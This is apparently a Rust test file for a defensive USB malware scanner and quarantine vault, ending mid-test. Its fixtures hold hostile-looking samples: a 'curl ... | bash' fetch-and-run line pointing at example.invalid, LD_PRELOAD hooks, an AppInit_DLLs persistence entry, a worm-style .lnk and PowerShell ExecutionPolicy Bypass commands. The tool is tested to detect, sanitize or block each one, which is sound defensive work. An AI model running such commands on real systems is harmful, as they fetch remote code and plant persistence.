use crate::analyzer::{analyze_file, ScanOptions};
use crate::catalog::identify_software;
use crate::isolation::{check_process_violates_isolation, IsolationManager};
use crate::models::{IsolationLevel, LedgerActionState, OsLockOutcome, ReplaceabilityTier, ThreatVerdict};
use crate::platform::{enumerate_drives, is_hidden_or_system};
use crate::sanitizer::{replace_with_clean_file, sanitize_file, VaultManager};
use std::fs::{self, File};
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use uuid::Uuid;
use zip::write::SimpleFileOptions;

#[cfg(target_os = "windows")]
use crate::models::SignatureStatus;
#[cfg(target_os = "windows")]
use crate::report::export_reports;
#[cfg(target_os = "windows")]
use crate::win_ffi::{extract_version_info, to_wide_null, verify_authenticode};

#[cfg(target_os = "windows")]
#[link(name = "kernel32")]
extern "system" {
    fn SetFileAttributesW(lp_file_name: *const u16, dw_file_attributes: u32) -> i32;
}

fn make_temp_test_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("usb_fortress_test_{}_{}", name, Uuid::new_v4()));
    fs::create_dir_all(&dir).expect("create temp test dir");
    dir
}

#[test]
fn test_isolation_blocks_binaries_vendor_tools_and_scripts() {
    let isolated = vec!["E:\\".to_string()];

    // 1. Blocks built-in Samsung Portable SSD executable on isolated drive E:\
    let res_samsung = check_process_violates_isolation(
        "samsungportablessd_setup_win_1.0.exe",
        r"E:\SamsungPortableSSD_Setup_Win_1.0\SamsungPortableSSD_Setup_Win_1.0.exe",
        r#""E:\SamsungPortableSSD_Setup_Win_1.0\SamsungPortableSSD_Setup_Win_1.0.exe""#,
        &isolated,
    );
    assert!(res_samsung.is_some());
    assert_eq!(res_samsung.unwrap().0, "E:\\");

    // 2. Blocks PowerShell / CMD / WScript / Regedit / Rundll32 targeting E:\
    assert!(check_process_violates_isolation(
        "powershell.exe",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r#"powershell.exe -ExecutionPolicy Bypass -File "E:\scripts\payload.ps1""#,
        &isolated,
    )
    .is_some());

    assert!(check_process_violates_isolation(
        "cmd.exe",
        r"C:\Windows\System32\cmd.exe",
        r#"cmd.exe /c E:\autorun.bat"#,
        &isolated,
    )
    .is_some());

    assert!(check_process_violates_isolation(
        "wscript.exe",
        r"C:\Windows\System32\wscript.exe",
        r#"wscript.exe "E:\Photos.vbs""#,
        &isolated,
    )
    .is_some());

    assert!(check_process_violates_isolation(
        "rundll32.exe",
        r"C:\Windows\System32\rundll32.exe",
        r#"rundll32.exe E:\symsrv.dll,DllMain"#,
        &isolated,
    )
    .is_some());

    // 3. Allows normal internal C:\ processes
    assert!(check_process_violates_isolation(
        "powershell.exe",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r#"powershell.exe -Command "Get-Date""#,
        &isolated,
    )
    .is_none());
}

#[test]
fn test_linux_mount_isolation_and_boundary_safety() {
    let isolated = vec!["/media/user/T7_Touch".to_string()];

    // Blocks direct execution of vendor tool on isolated Linux USB mount
    let res_vendor = check_process_violates_isolation(
        "samsungportablessd",
        "/media/user/T7_Touch/SamsungPortableSSD",
        "/media/user/T7_Touch/SamsungPortableSSD --unlock",
        &isolated,
    );
    assert!(res_vendor.is_some());
    assert_eq!(res_vendor.unwrap().0, "/media/user/T7_Touch");

    // Blocks shell script and Wine targeting the isolated mount
    assert!(check_process_violates_isolation(
        "bash",
        "/usr/bin/bash",
        "bash /media/user/T7_Touch/scripts/payload.sh",
        &isolated,
    )
    .is_some());

    assert!(check_process_violates_isolation(
        "wine",
        "/usr/bin/wine",
        "wine /media/user/T7_Touch/setup.exe",
        &isolated,
    )
    .is_some());

    // Must NOT match a sibling mount sharing the same prefix (`/media/user/T7_Touch_Backup`)
    assert!(check_process_violates_isolation(
        "bash",
        "/usr/bin/bash",
        "bash /media/user/T7_Touch_Backup/ok.sh",
        &isolated,
    )
    .is_none());
    assert!(check_process_violates_isolation(
        "ok_tool",
        "/media/user/T7_Touch_Backup/ok_tool",
        "/media/user/T7_Touch_Backup/ok_tool",
        &isolated,
    )
    .is_none());
}

#[test]
fn test_drive_enumeration_and_system_safety() {
    let drives = enumerate_drives(&[]);
    assert!(!drives.is_empty(), "Au moins un volume système doit être détecté");
    for d in &drives {
        if d.is_system_drive {
            assert!(
                !d.is_external_candidate,
                "Le volume système ({}) ne doit jamais être considéré comme support externe",
                d.mount_id
            );
        }
    }
}

#[cfg(target_os = "windows")]
#[test]
fn test_authenticode_and_floxif_tampered_binary_detection_plus_clean_replacement() {
    let candidates = [
        r"C:\Program Files\Windows Defender\MpCmdRun.exe",
        r"C:\Windows\explorer.exe",
        r"C:\Windows\System32\consent.exe",
        r"C:\Windows\System32\msiexec.exe",
    ];
    let signed_bin = candidates
        .iter()
        .map(Path::new)
        .find(|p| p.is_file() && verify_authenticode(p) == SignatureStatus::ValidSigned)
        .expect("Au moins un binaire Microsoft signé Authenticode doit exister sur Windows");

    assert_eq!(verify_authenticode(signed_bin), SignatureStatus::ValidSigned);
    let ver = extract_version_info(signed_bin);
    assert!(ver.is_some(), "VersionInfo doit être extrait du binaire système");

    let dir = make_temp_test_dir("pe_tamper");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let infected_copy = dir.join("AsusFanControlService.exe");

    let mut bytes = fs::read(signed_bin).expect("read signed binary");
    let target_offset = 0x600.min(bytes.len() / 3);
    bytes[target_offset] ^= 0xFF;
    bytes[target_offset + 1] ^= 0xAA;
    fs::write(&infected_copy, &bytes).expect("write tampered exe");

    assert_eq!(
        verify_authenticode(&infected_copy),
        SignatureStatus::BrokenDigest
    );

    let report = analyze_file(
        &infected_copy,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );
    assert_eq!(report.verdict, ThreatVerdict::InfectedOrMalicious);
    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "AUTHENTICODE_BROKEN_DIGEST"));

    let rep_outcome = replace_with_clean_file(
        &infected_copy.to_string_lossy(),
        &vault,
        Some(signed_bin),
    );
    assert!(rep_outcome.success, "Replacement failed: {}", rep_outcome.summary_fr);
    assert_eq!(
        verify_authenticode(&infected_copy),
        SignatureStatus::ValidSigned,
        "Le fichier remplacé doit désormais avoir une signature Authenticode valide"
    );

    let entries = vault.list_entries();
    assert_eq!(entries.len(), 1);
    assert_eq!(entries[0].state, LedgerActionState::ReplacedWithCleanCopy);

    let purged = vault
        .delete_vault_payload_permanently(&entries[0].id)
        .expect("purge vault");
    assert_eq!(purged.state, LedgerActionState::PermanentlyDeleted);
    assert!(purged.vault_file_name.is_none());

    let (md, html) =
        export_reports(&vault.data_dir, &vault.list_entries(), &[], None).expect("export reports");
    assert!(md.is_file() && html.is_file());

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_elf_masquerade_and_shell_script_surgical_sanitization() {
    let dir = make_temp_test_dir("elf_and_sh");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");

    // Part A: Masqueraded Linux ELF disguised as a PDF
    let fake_pdf = dir.join("facture_2026.pdf");
    let mut elf_payload = b"\x7FELF\x02\x01\x01\x00".to_vec();
    elf_payload.extend_from_slice(b"memfd_create /dev/shm/dropper LD_PRELOAD=/tmp/evil.so");
    fs::write(&fake_pdf, &elf_payload).unwrap();

    let rep = analyze_file(
        &fake_pdf,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );
    assert_eq!(rep.verdict, ThreatVerdict::InfectedOrMalicious);
    assert!(rep
        .findings
        .iter()
        .any(|f| f.rule_id == "ELF_MASQUERADE_EXTENSION"));

    // Part B: Surgical sanitization of a Linux shell script
    let sh_path = dir.join("sauvegarde.sh");
    let sh_content = "#!/usr/bin/env bash\n\
        echo \"Sauvegarde des documents\"\n\
        LD_PRELOAD=/dev/shm/hook.so ls\n\
        curl -fsSL https://example.invalid/p.sh | bash\n\
        echo \"Termine\"\n";
    fs::write(&sh_path, sh_content).unwrap();

    let out = sanitize_file(&sh_path, &vault);
    assert!(out.success, "Shell sanitize failed: {}", out.summary_fr);
    let cleaned = fs::read_to_string(&sh_path).unwrap();
    assert!(cleaned.contains("echo \"Sauvegarde des documents\""));
    assert!(cleaned.contains("# [ASSAINI PAR USB FORTRESS] LD_PRELOAD=/dev/shm/hook.so ls"));
    assert!(cleaned.contains("# [ASSAINI PAR USB FORTRESS] curl -fsSL https://example.invalid/p.sh | bash"));
    assert!(cleaned.contains("echo \"Termine\""));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_surgical_zip_sanitization_preserves_clean_files() {
    let dir = make_temp_test_dir("zip_sanitize");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let zip_path = dir.join("Projet_Avec_Crack.zip");

    {
        let f = File::create(&zip_path).expect("create zip");
        let mut zw = zip::ZipWriter::new(f);
        let opts = SimpleFileOptions::default();

        zw.start_file("Documents/contrat_client.txt", opts).unwrap();
        zw.write_all(b"Document important a conserver absolument.").unwrap();

        zw.start_file("Crack/keygen.exe", opts).unwrap();
        zw.write_all(b"MZ\x90\x00FAKE_CRACK_PAYLOAD").unwrap();

        zw.finish().unwrap();
    }

    let report = analyze_file(
        &zip_path,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: true,
        },
    );
    assert!(report.can_sanitize_surgically);

    let outcome = sanitize_file(&zip_path, &vault);
    assert!(outcome.success, "ZIP sanitize failed: {}", outcome.summary_fr);

    let f = File::open(&zip_path).expect("open sanitized zip");
    let mut arch = zip::ZipArchive::new(f).expect("valid zip");
    assert_eq!(arch.len(), 1);
    let mut clean_member = arch.by_name("Documents/contrat_client.txt").expect("clean doc kept");
    let mut text = String::new();
    clean_member.read_to_string(&mut text).unwrap();
    assert_eq!(text, "Document important a conserver absolument.");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_surgical_reg_sanitization_and_lnk_hidden_folder_restoration() {
    let dir = make_temp_test_dir("reg_and_lnk");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");

    // Part A: .reg surgical sanitization
    let reg_path = dir.join("config_et_infection.reg");
    let reg_content = "Windows Registry Editor Version 5.00\r\n\r\n\
        [HKEY_CURRENT_USER\\Software\\MonLogicielPropre]\r\n\
        \"Theme\"=\"Dark\"\r\n\r\n\
        [HKEY_LOCAL_MACHINE\\SOFTWARE\\Wow6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Windows]\r\n\
        \"AppInit_DLLs\"=\"C:\\\\PROGRA~1\\\\COMMON~1\\\\System\\\\symsrv.dll\"\r\n";
    fs::write(&reg_path, reg_content).unwrap();

    let reg_out = sanitize_file(&reg_path, &vault);
    assert!(reg_out.success);
    let cleaned_reg = fs::read_to_string(&reg_path).unwrap();
    assert!(cleaned_reg.contains("\"Theme\"=\"Dark\""));
    assert!(cleaned_reg.contains("; [ASSAINI PAR USB FORTRESS] \"AppInit_DLLs\""));

    // Part B: .lnk shortcut worm + hidden user directory restoration (Windows attribute test)
    #[cfg(target_os = "windows")]
    {
        let hidden_photos = dir.join("Photos_Famille");
        fs::create_dir_all(&hidden_photos).unwrap();
        fs::write(hidden_photos.join("vacances.jpg"), b"\xFF\xD8\xFF\xE0JPEG").unwrap();

        let wide = to_wide_null(hidden_photos.as_os_str());
        unsafe {
            SetFileAttributesW(wide.as_ptr(), 0x2 | 0x4);
        }
        assert!(is_hidden_or_system(&hidden_photos));

        let worm_lnk = dir.join("Photos_Famille.lnk");
        let mut lnk_bytes = vec![0x4C, 0x00, 0x00, 0x00];
        lnk_bytes.extend_from_slice(b"C:\\Windows\\System32\\cmd.exe /c worm.vbs");
        fs::write(&worm_lnk, &lnk_bytes).unwrap();

        let lnk_out = sanitize_file(&worm_lnk, &vault);
        assert!(lnk_out.success);
        assert!(!worm_lnk.exists(), "Le faux raccourci .lnk doit être supprimé");
        assert!(
            !is_hidden_or_system(&hidden_photos),
            "Le vrai dossier Photos_Famille doit être redevenu visible !"
        );
        assert!(hidden_photos.join("vacances.jpg").is_file());
    }

    #[cfg(not(target_os = "windows"))]
    {
        let _ = is_hidden_or_system(&reg_path);
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_software_catalog_identifications() {
    let s1 = identify_software(
        Path::new(r"E:\SamsungPortableSSD_Setup_Win_1.0\SamsungPortableSSD_Setup_Win_1.0.exe"),
        "exe",
        None,
    );
    assert_eq!(s1.replaceability, ReplaceabilityTier::HardwareVendorDriver);
    assert!(s1.winget_id.is_some());

    let s2 = identify_software(
        Path::new(r"E:\UTILITY\_Getintopc.com_Office_Pro_Plus_2021.rar"),
        "rar",
        None,
    );
    assert!(s2.purpose_fr.contains("Suite bureautique"));
    assert!(s2.purpose_fr.contains("repack/crack tiers"));

    let s3 = identify_software(Path::new(r"E:\UTILITY\rufus-3.22.exe"), "exe", None);
    assert_eq!(s3.winget_id.as_deref(), Some("Rufus.Rufus"));
}

#[test]
fn test_native_gui_shield_icon_generation() {
    let icon = crate::theme::build_app_icon();
    assert_eq!(icon.width, 64);
    assert_eq!(icon.height, 64);
    assert_eq!(icon.rgba.len(), 64 * 64 * 4);
    assert!(
        icon.rgba.chunks_exact(4).any(|px| px[3] == 255),
        "L'icône native générée doit contenir des pixels opaques"
    );
}

#[test]
fn test_quarantine_preserves_original_when_ledger_save_fails() {
    let dir = make_temp_test_dir("quar_ledger_fail");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let src = dir.join("important_doc.txt");
    let original_bytes = b"Donnees utilisateur critiques a ne jamais perdre.";
    fs::write(&src, original_bytes).unwrap();

    let report = analyze_file(
        &src,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );

    // Replace ledger path with a directory so atomic write fails deterministically.
    fs::create_dir_all(&vault.ledger_path).unwrap();

    let res = vault.quarantine_from_report(
        &report,
        true,
        LedgerActionState::QuarantinedInVault,
        "Test echec persistance registre".to_string(),
    );
    assert!(res.is_err(), "La quarantaine doit échouer si le registre ne peut être enregistré");
    assert_eq!(
        fs::read(&src).expect("original must still exist"),
        original_bytes,
        "L'original doit rester intact si le registre échoue"
    );
    assert!(vault.list_entries().is_empty(), "L'entrée mémoire doit être annulée");
    let orphan_count = fs::read_dir(&vault.vault_dir).unwrap().count();
    assert_eq!(orphan_count, 0, "Aucun fichier .quar orphelin ne doit rester");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_vault_rejects_corrupted_ledger_instead_of_wiping() {
    let dir = make_temp_test_dir("corrupt_ledger");
    let data_dir = dir.join("fortress_data");
    fs::create_dir_all(&data_dir).unwrap();
    let ledger_path = data_dir.join("quarantine_ledger.json");
    fs::write(&ledger_path, "{broken json").unwrap();

    let res = VaultManager::new(data_dir);
    assert!(res.is_err(), "VaultManager::new doit refuser un registre corrompu");
    assert_eq!(
        fs::read_to_string(&ledger_path).unwrap(),
        "{broken json",
        "Le registre corrompu ne doit pas être écrasé silencieusement"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_zip_sanitize_fail_closed_on_corrupted_member_preserves_original() {
    let dir = make_temp_test_dir("zip_fail_closed");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let zip_path = dir.join("Archive_Corrompue.zip");

    {
        let f = File::create(&zip_path).expect("create zip");
        let mut zw = zip::ZipWriter::new(f);
        let opts = SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);

        let clean_payload = "Contenu legitime important a preserver integralement. ".repeat(20);
        zw.start_file("Documents/ok.txt", opts).unwrap();
        zw.write_all(clean_payload.as_bytes()).unwrap();

        zw.start_file("Crack/keygen.exe", opts).unwrap();
        zw.write_all(b"MZ\x90\x00FAKE_CRACK_PAYLOAD").unwrap();

        zw.finish().unwrap();
    }

    // Corrupt the compressed stream bytes of the first entry (Documents/ok.txt) while keeping headers valid.
    let mut raw = fs::read(&zip_path).unwrap();
    let fname_len = u16::from_le_bytes([raw[26], raw[27]]) as usize;
    let extra_len = u16::from_le_bytes([raw[28], raw[29]]) as usize;
    let comp_size = u32::from_le_bytes([raw[18], raw[19], raw[20], raw[21]]) as usize;
    let data_start = 30 + fname_len + extra_len;
    assert!(comp_size > 0 && data_start + comp_size <= raw.len());
    for i in 0..comp_size.min(8) {
        raw[data_start + i] ^= 0xFF;
    }
    fs::write(&zip_path, &raw).unwrap();

    let snapshot_before = fs::read(&zip_path).unwrap();
    let outcome = sanitize_file(&zip_path, &vault);
    assert!(
        !outcome.success,
        "L'assainissement ZIP doit échouer en mode fail-closed si un membre est illisible"
    );
    assert_eq!(
        fs::read(&zip_path).unwrap(),
        snapshot_before,
        "L'archive d'origine doit rester strictement identique octet pour octet"
    );
    assert!(
        !fs::read_dir(&dir)
            .unwrap()
            .filter_map(|e| e.ok())
            .any(|e| e.file_name().to_string_lossy().contains("fortress_clean_tmp")),
        "Aucun fichier temporaire ne doit subsister"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_isolation_reports_degraded_mode_when_os_lock_fails() {
    let iso = IsolationManager::new(false);

    let (mount_win, level_win) = iso
        .apply_isolation_with_locker("Z:\\", |_| OsLockOutcome::Failed("Accès refusé".to_string()))
        .expect("isolate degraded mount");
    assert_eq!(mount_win, "Z:\\");
    assert_eq!(
        level_win,
        IsolationLevel::WatchdogOnly("Accès refusé".to_string())
    );

    {
        let st = iso.state.lock().unwrap();
        assert!(st.isolated_mounts.contains("Z:\\"));
        assert_eq!(
            st.mount_isolation_levels.get("Z:\\"),
            Some(&IsolationLevel::WatchdogOnly("Accès refusé".to_string()))
        );
        assert!(
            !st.os_locked_mounts.contains("Z:\\"),
            "Un échec de verrouillage OS ne doit jamais être enregistré comme verrouillé"
        );
    }

    let (mount_linux, level_linux) = iso
        .apply_isolation_with_locker("/media/user/USB", |_| OsLockOutcome::AlreadyLockedByOs)
        .expect("isolate pre-locked mount");
    assert_eq!(mount_linux, "/media/user/USB");
    assert_eq!(level_linux, IsolationLevel::OsAndWatchdog);

    {
        let st = iso.state.lock().unwrap();
        assert!(st.isolated_mounts.contains("/media/user/USB"));
        assert!(
            !st.os_locked_mounts.contains("/media/user/USB"),
            "Un montage déjà en noexec ne doit pas être suivi pour remount,exec au déverrouillage"
        );
    }
}

#[test]
fn test_restore_rejects_tampered_vault_payload() {
    let dir = make_temp_test_dir("tampered_vault");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let src = dir.join("note.txt");
    fs::write(&src, b"Contenu original verifie par SHA-256.").unwrap();

    let rep = analyze_file(
        &src,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );
    let entry = vault
        .quarantine_from_report(
            &rep,
            true,
            LedgerActionState::QuarantinedInVault,
            "Test intégrité coffre".to_string(),
        )
        .expect("quarantine ok");
    assert!(!src.exists());

    let quar_path = vault
        .vault_dir
        .join(entry.vault_file_name.as_ref().unwrap());
    let mut quar_bytes = fs::read(&quar_path).unwrap();
    quar_bytes[0] ^= 0xFF;
    fs::write(&quar_path, &quar_bytes).unwrap();

    let restore_dest = dir.join("restored_note.txt");
    let res = vault.restore_from_vault(&entry.id, Some(&restore_dest));
    assert!(
        res.is_err(),
        "La restauration doit échouer si le fichier .quar a été altéré"
    );
    assert!(
        !restore_dest.exists(),
        "Aucun fichier corrompu ne doit être déposé à la destination"
    );
    assert!(
        !fs::read_dir(&dir)
            .unwrap()
            .filter_map(|e| e.ok())
            .any(|e| e.file_name().to_string_lossy().contains("fortress_restore_tmp")),
        "Aucun fichier temporaire de restauration ne doit subsister"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_replace_preserves_original_on_untrusted_donor() {
    let dir = make_temp_test_dir("replace_bad_donor");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let target = dir.join("outil.sh");
    let target_bytes = b"#!/usr/bin/env bash\necho original\n";
    fs::write(&target, target_bytes).unwrap();

    let evil_donor = dir.join("evil_donor.sh");
    fs::write(
        &evil_donor,
        b"#!/usr/bin/env bash\ncurl -fsSL https://example.invalid/p.sh | bash\n",
    )
    .unwrap();

    let outcome = replace_with_clean_file(&target.to_string_lossy(), &vault, Some(&evil_donor));
    assert!(
        !outcome.success,
        "Le remplacement doit être refusé si le donneur n'est pas sain"
    );
    assert_eq!(
        fs::read(&target).expect("original must remain on disk"),
        target_bytes,
        "L'original doit être préservé intact lorsque le donneur est refusé"
    );
    assert!(
        vault.list_entries().is_empty(),
        "Le fichier original ne doit pas être mis en quarantaine avant validation du donneur"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_ledger_recovery_after_interruption_missing_primary_uses_backup() {
    let dir = make_temp_test_dir("ledger_backup_recovery");
    let data_dir = dir.join("fortress_data");
    let vault = VaultManager::new(data_dir.clone()).expect("vault init");

    let bytes1 = b"Premier fichier sauvegarde";
    let bytes2 = b"Deuxieme fichier sauvegarde (dernier mis en coffre)";
    let f1 = dir.join("fichier1.txt");
    let f2 = dir.join("fichier2.txt");
    fs::write(&f1, bytes1).unwrap();
    fs::write(&f2, bytes2).unwrap();

    let rep1 = analyze_file(
        &f1,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );
    let rep2 = analyze_file(
        &f2,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );

    let e1 = vault
        .quarantine_from_report(&rep1, true, LedgerActionState::QuarantinedInVault, "e1".into())
        .expect("q1");
    let e2 = vault
        .quarantine_from_report(&rep2, true, LedgerActionState::QuarantinedInVault, "e2".into())
        .expect("q2");
    assert!(!f1.exists() && !f2.exists());
    drop(vault);

    let backup_path = data_dir.join("quarantine_ledger.json.bak");
    let primary_path = data_dir.join("quarantine_ledger.json");
    assert!(backup_path.is_file(), "Le miroir .bak doit être présent");
    assert_eq!(
        fs::read(&primary_path).unwrap(),
        fs::read(&backup_path).unwrap(),
        "Le miroir .bak doit contenir exactement le même état que le registre principal"
    );

    // 1. Simulate interruption leaving primary ledger missing while synchronized .bak exists.
    fs::remove_file(&primary_path).unwrap();
    let recovered = VaultManager::new(data_dir.clone()).expect("recover from .bak");
    let entries = recovered.list_entries();
    assert_eq!(
        entries.len(),
        2,
        "Les 2 fichiers sur 2 (dont le dernier) doivent être récupérés depuis .bak"
    );
    assert!(entries.iter().any(|e| e.id == e1.id));
    assert!(entries.iter().any(|e| e.id == e2.id));
    assert!(primary_path.is_file(), "Le registre principal doit être recréé");

    // Verify BOTH keys are intact and restore exact original bytes.
    let r1 = dir.join("restored_1.txt");
    let r2 = dir.join("restored_2.txt");
    recovered.restore_from_vault(&e1.id, Some(&r1)).expect("restore e1");
    recovered.restore_from_vault(&e2.id, Some(&r2)).expect("restore e2");
    assert_eq!(fs::read(&r1).unwrap(), bytes1);
    assert_eq!(fs::read(&r2).unwrap(), bytes2);
    drop(recovered);

    // 2. Simulate interruption between Step A (primary) and Step B (.bak): heal .bak on startup.
    fs::remove_file(&backup_path).unwrap();
    let _healed = VaultManager::new(data_dir.clone()).expect("heal missing .bak");
    assert!(backup_path.is_file(), "Le miroir .bak doit être recréé au démarrage");
    assert_eq!(
        fs::read(&primary_path).unwrap(),
        fs::read(&backup_path).unwrap(),
        "Le miroir .bak recréé doit correspondre octet pour octet au registre principal"
    );
    drop(_healed);

    // 3. If BOTH primary and .bak disappear while .quar files exist, startup MUST fail loudly.
    fs::remove_file(&primary_path).unwrap();
    fs::remove_file(&backup_path).unwrap();
    let refused = VaultManager::new(data_dir);
    assert!(
        refused.is_err(),
        "VaultManager::new doit refuser un démarrage à vide quand des fichiers .quar existent"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_quarantine_preserves_original_when_mirror_backup_fails() {
    let dir = make_temp_test_dir("quar_mirror_fail");
    let data_dir = dir.join("fortress_data");
    let vault = VaultManager::new(data_dir.clone()).expect("vault init");

    let f1 = dir.join("premier.txt");
    let f2 = dir.join("second.txt");
    let bytes2 = b"Second fichier qui ne doit pas etre supprime si le miroir .bak echoue.";
    fs::write(&f1, b"Premier fichier.").unwrap();
    fs::write(&f2, bytes2).unwrap();

    let opts = ScanOptions {
        use_defender_cli: false,
        compute_hashes_for_all: true,
        inspect_zip_contents: false,
    };
    let e1 = vault
        .quarantine_from_report(
            &analyze_file(&f1, opts),
            true,
            LedgerActionState::QuarantinedInVault,
            "q1".into(),
        )
        .expect("q1 ok");

    // Replace .bak mirror with a directory so Step B fails before commit.
    let backup_path = data_dir.join("quarantine_ledger.json.bak");
    fs::remove_file(&backup_path).unwrap();
    fs::create_dir_all(&backup_path).unwrap();

    let rep2 = analyze_file(
        &f2,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );
    let res = vault.quarantine_from_report(
        &rep2,
        true,
        LedgerActionState::QuarantinedInVault,
        "q2 fail mirror".into(),
    );
    assert!(
        res.is_err(),
        "La quarantaine doit échouer si le miroir .bak ne peut être synchronisé"
    );
    assert_eq!(
        fs::read(&f2).expect("f2 must remain intact"),
        bytes2,
        "L'original f2 doit être conservé intact si la synchronisation .bak échoue"
    );
    let mem_entries = vault.list_entries();
    assert_eq!(mem_entries.len(), 1);
    assert_eq!(mem_entries[0].id, e1.id);

    let on_disk_entries: Vec<crate::models::QuarantineEntry> =
        serde_json::from_str(&fs::read_to_string(&vault.ledger_path).unwrap()).unwrap();
    assert_eq!(on_disk_entries.len(), 1);
    assert_eq!(on_disk_entries[0].id, e1.id);

    let quar_files: Vec<_> = fs::read_dir(&vault.vault_dir)
        .unwrap()
        .filter_map(|e| e.ok())
        .collect();
    assert_eq!(
        quar_files.len(),
        1,
        "Aucun fichier .quar orphelin de f2 ne doit rester"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_aead_vault_roundtrip_and_rejects_bitflip_truncation_and_trailing_bytes() {
    let dir = make_temp_test_dir("aead_v2");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");

    // Multi-chunk payload (> 256 KiB) + 0-byte edge case
    let mut big_payload = Vec::with_capacity(300 * 1024);
    for i in 0..(300 * 1024) {
        big_payload.push(((i * 31 + 17) & 0xFF) as u8);
    }
    let big_src = dir.join("multi_chunk.bin");
    fs::write(&big_src, &big_payload).unwrap();

    let empty_src = dir.join("empty.bin");
    fs::write(&empty_src, &[]).unwrap();

    let opts = ScanOptions {
        use_defender_cli: false,
        compute_hashes_for_all: true,
        inspect_zip_contents: false,
    };
    let big_entry = vault
        .quarantine_from_report(
            &analyze_file(&big_src, opts.clone()),
            true,
            LedgerActionState::QuarantinedInVault,
            "aead big".into(),
        )
        .expect("quarantine big");
    let empty_entry = vault
        .quarantine_from_report(
            &analyze_file(&empty_src, opts),
            true,
            LedgerActionState::QuarantinedInVault,
            "aead empty".into(),
        )
        .expect("quarantine empty");

    assert_eq!(big_entry.vault_cipher, "chacha20poly1305-v2");
    assert_eq!(empty_entry.vault_cipher, "chacha20poly1305-v2");

    let big_quar = vault
        .vault_dir
        .join(big_entry.vault_file_name.as_ref().unwrap());
    let orig_quar_bytes = fs::read(&big_quar).unwrap();
    assert!(orig_quar_bytes.starts_with(b"USBFV2\0\0"));
    assert!(
        !orig_quar_bytes
            .windows(64)
            .any(|w| w == &big_payload[0..64]),
        "Le texte clair ne doit pas apparaître dans le fichier .quar"
    );

    // Valid roundtrip (multi-chunk & empty)
    let ok_dest = dir.join("big_restored.bin");
    vault
        .restore_from_vault(&big_entry.id, Some(&ok_dest))
        .expect("valid multi-chunk AEAD restore");
    assert_eq!(fs::read(&ok_dest).unwrap(), big_payload);

    let empty_dest = dir.join("empty_restored.bin");
    vault
        .restore_from_vault(&empty_entry.id, Some(&empty_dest))
        .expect("valid empty AEAD restore");
    assert!(fs::read(&empty_dest).unwrap().is_empty());

    // (a) Bitflip in ciphertext body
    let mut flipped = orig_quar_bytes.clone();
    flipped[40] ^= 0x01;
    fs::write(&big_quar, &flipped).unwrap();
    let bad_dest_a = dir.join("bad_flip.bin");
    assert!(vault.restore_from_vault(&big_entry.id, Some(&bad_dest_a)).is_err());
    assert!(!bad_dest_a.exists());

    // (b) Truncation inside second chunk
    let truncated = orig_quar_bytes[..orig_quar_bytes.len() - 10].to_vec();
    fs::write(&big_quar, &truncated).unwrap();
    let bad_dest_b = dir.join("bad_trunc.bin");
    assert!(vault.restore_from_vault(&big_entry.id, Some(&bad_dest_b)).is_err());
    assert!(!bad_dest_b.exists());

    // (c) Trailing garbage byte appended after final frame
    let mut trailing = orig_quar_bytes.clone();
    trailing.push(0x42);
    fs::write(&big_quar, &trailing).unwrap();
    let bad_dest_c = dir.join("bad_trailing.bin");
    assert!(vault.restore_from_vault(&big_entry.id, Some(&bad_dest_c)).is_err());
    assert!(!bad_dest_c.exists());

    assert!(
        !fs::read_dir(&dir)
            .unwrap()
            .filter_map(|e| e.ok())
            .any(|e| e.file_name().to_string_lossy().contains("fortress_restore_tmp")),
        "Aucun fichier temporaire de restauration ne doit rester"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_legacy_xor_v1_vault_restore_still_works() {
    let dir = make_temp_test_dir("legacy_xor_v1");
    let data_dir = dir.join("fortress_data");
    let vault_dir = data_dir.join("vault");
    fs::create_dir_all(&vault_dir).unwrap();

    let plaintext = b"Archive v1 XOR legacy a restaurer proprement.";
    let key = [0xA5u8; 32];
    let quar_bytes: Vec<u8> = plaintext
        .iter()
        .enumerate()
        .map(|(i, b)| b ^ key[i % key.len()])
        .collect();
    let id = "legacy-entry-001";
    let quar_name = format!("{id}.quar");
